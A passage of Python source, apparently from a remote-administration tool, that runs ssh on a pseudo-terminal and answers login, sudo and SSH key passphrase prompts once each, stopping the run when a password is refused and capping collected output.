    remote terminal (``-tt``) needs: ``sudo``'s prompt then travels back over
    the channel to ssh's stdout, and the answer has to go into ssh's stdin to be
    forwarded on. Routing both through the pty keeps the secret in a terminal
    from end to end instead of putting it through a pipe.

    ``prompts`` decides what is typed. When it says a password was refused the
    child is stopped: nothing else will ever be typed, and the program at the
    prompt would wait there until the run's own timeout."""
    import pty

    parent_fd, child_fd = pty.openpty()
    try:
        _silence_echo(parent_fd)
        proc = await asyncio.create_subprocess_exec(
            *argv,
            env=inherited_env() if env is None else env,
            stdin=child_fd if tty_stdio else asyncio.subprocess.PIPE,
            stdout=child_fd if tty_stdio else asyncio.subprocess.PIPE,
            stderr=child_fd,          # prompts and diagnostics go to the tty
            start_new_session=True,   # the pty becomes the controlling terminal
            preexec_fn=_make_controlling_tty(child_fd),
        )
    except BaseException as exc:
        os.close(parent_fd)
        os.close(child_fd)
        if not isinstance(exc, OSError):
            raise
        raise SshError(f"cannot start ssh: {exc}") from exc
    os.close(child_fd)

    collected = bytearray()

    def on_tty(chunk: bytes) -> None:
        """Watch the terminal side: answer prompts, collect diagnostics."""
        _collect(collected, chunk, on_output)
        answer = prompts.feed(chunk)
        if answer is not None:
            try:
                os.write(parent_fd, answer)
            except OSError:
                pass
        if prompts.refused:
            _kill(proc)

    stop_tty = watch_pty(parent_fd, on_tty)

    async def pump_stdout() -> None:
        while True:
            chunk = await proc.stdout.read(65536)
            if not chunk:
                return
            prompts.connected = True      # the far command is running
            _collect(collected, chunk, on_output)

    async def feed_stdin() -> None:
        try:
            if stdin_data:
                proc.stdin.write(stdin_data)
                await proc.stdin.drain()
            proc.stdin.close()
        except (BrokenPipeError, ConnectionResetError, OSError):
            pass

    # With tty_stdio there are no pipes to pump: stdin and stdout are the pty,
    # which the reader above already watches and the prompt answerer writes to.
    tasks = []
    if not tty_stdio:
        tasks.append(asyncio.create_task(pump_stdout()))
        tasks.append(asyncio.create_task(feed_stdin()))
    try:
        async with asyncio.timeout(timeout):
            status = await proc.wait()
        # What was written last says how it ended, and the exit can be seen
        # before it is read.
        if tasks:
            await asyncio.wait(tasks, timeout=DRAIN_TIMEOUT)
        for _ in range(MAX_OUTPUT // 1024):
            chunk = _read_fd(parent_fd)
            if not chunk:
                break
            on_tty(chunk)
    except asyncio.TimeoutError:
        _kill(proc)
        status = TIMED_OUT
        collected += b"\n[nmesh] timed out\n"
    finally:
        stop_tty()
        for task in tasks:
            task.cancel()
        await asyncio.gather(*tasks, return_exceptions=True)
        try:
            os.close(parent_fd)
        except OSError:
            pass
    text = bytes(collected).decode("utf-8", "replace")
    return status, text


def _make_controlling_tty(child_fd: int):
    """Make the child's session own the pty, so OpenSSH finds a terminal to
    prompt on. Runs in the forked child, before exec — keep it tiny."""
    def _setup() -> None:
        try:
            os.setsid()
        except OSError:
            pass
        try:
            import fcntl
            import termios
            fcntl.ioctl(child_fd, termios.TIOCSCTTY, 0)
        except Exception:
            pass
    return _setup


def _read_fd(fd: int) -> bytes:
    try:
        return os.read(fd, 4096)
    except (OSError, ValueError):
        return b""


def _collect(buffer: bytearray, chunk: bytes, on_output) -> None:
    """Append bounded output and stream it on. Past the cap we keep counting the
    run but stop growing — a chatty remote cannot exhaust us."""
    if len(buffer) < MAX_OUTPUT:
        buffer += chunk[:MAX_OUTPUT - len(buffer)]
    if on_output is not None:
        try:
            on_output(chunk.decode("utf-8", "replace"))
        except Exception:
            pass


class _Prompts:
    """What to type into the terminal ``ssh`` runs on, decided as it is written.

    Two secrets can be wanted there and their prompts look alike, so *when* one
    comes decides. The login password goes to the first prompt, before the far
    command has said anything. The administrator's goes to the one that follows
    :data:`ELEVATE_ASK`, which the install script writes just before it calls
    ``sudo`` or ``su``. A prompt that is neither is output, and typing at it
    would put a password into some other program, or on the screen.

    Each is typed **once**. Asked again, it was wrong, and typing it again only
    burns attempts against a lockout: ``refused`` then says so, as the arguments
    of an :class:`SshError`, and the run ends there."""

    def __init__(self, creds: SshCredentials, *, escalates: bool = False,
                 answer_sudo: bool = False) -> None:
        self._creds = creds
        self._escalates = escalates
        self._answer_sudo = (answer_sudo and creds.can_sudo
                             and creds.sudo_user is None)
        self._tail = b""
        self._login_typed = False
        self._sudo_typed = False
        self._asking = False
        self._typed = False
        self._elevations = 0
        self.connected = False
        self.refused: tuple[str, str] | None = None

    def feed(self, chunk: bytes) -> bytes | None:
        text = self._tail + chunk.lower()
        if self._escalates:
            end = 0
            for mark in _ELEVATE_MARK.finditer(text):
                end = mark.end()
                self.connected = True
                self._asking = mark.group(1) == b"ask"
                if self._asking:
                    self._typed = False
                    self._elevations += 1
            text = text[end:]
        if b"::step::" in text:
            self.connected = True
        self._tail = text[-_PROMPT_TAIL:]
        if self.refused or not _PASSWORD_PROMPT.search(self._tail):
            return None
        secret = self._answer(bool(_SUDO_PROMPT.search(self._tail)))
        if secret is None:
            return None
        self._tail = b""              # never match the same prompt twice
        return secret.encode("utf-8") + b"\n"

    def _answer(self, sudo: bool) -> str | None:
        creds = self._creds
        if self._asking:
            if not creds.elevate_secret:
                self.refused = ("the administrator account asks for a password "
                                "and none was given", "elevation_password_missing")
            elif self._typed or self._elevations > _MAX_ELEVATIONS:
                self.refused = ("the administrator password was refused",
                                "elevation_refused")
            else:
                self._typed = True
                return creds.elevate_secret
            return None
        if not self.connected:
            if creds._password is None:
                return None
            if self._login_typed:
                self.refused = ("authentication failed", "auth_failed")
                return None
            self._login_typed = True
            return creds._password
        if sudo and self._answer_sudo and creds.elevate_secret:
            if self._sudo_typed:
                self.refused = ("sudo asked for the password a second time",
                                "elevation_refused")
                return None
            self._sudo_typed = True
            return creds.elevate_secret
        return None


class _Passphrase:
    """The same, for ``ssh-add``: a program of this machine, and one prompt."""

    def __init__(self, creds: SshCredentials) -> None:
        self._secret = creds._key_passphrase
        self._tail = b""
        self._typed = False
        self.connected = False
        self.refused: tuple[str, str] | None = None

    def feed(self, chunk: bytes) -> bytes | None:
        self._tail = (self._tail + chunk.lower())[-_PROMPT_TAIL:]
        if self.refused or not _PASSPHRASE_PROMPT.search(self._tail):
            return None
        self._tail = b""
        if self._typed or not self._secret:
            self.refused = ("that passphrase does not open the private key",
                            "passphrase_refused")
            return None
        self._typed = True
        return self._secret.encode("utf-8") + b"\n"


def _kill(proc) -> None:
    try:
        proc.kill()
    except (ProcessLookupError, OSError):
        pass


async def kill_and_reap(proc, wait: float = 5.0) -> None:
    """Kill a child and collect it, bounded.

    A killed child that is never waited for stays a zombie and keeps its pipes
    for as long as this process lives; asyncio closes the pipe transports only
    once the exit has been seen. Never raises."""
    _kill(proc)
    try:
        async with asyncio.timeout(wait):
            await proc.wait()
    except (asyncio.TimeoutError, OSError):
        pass
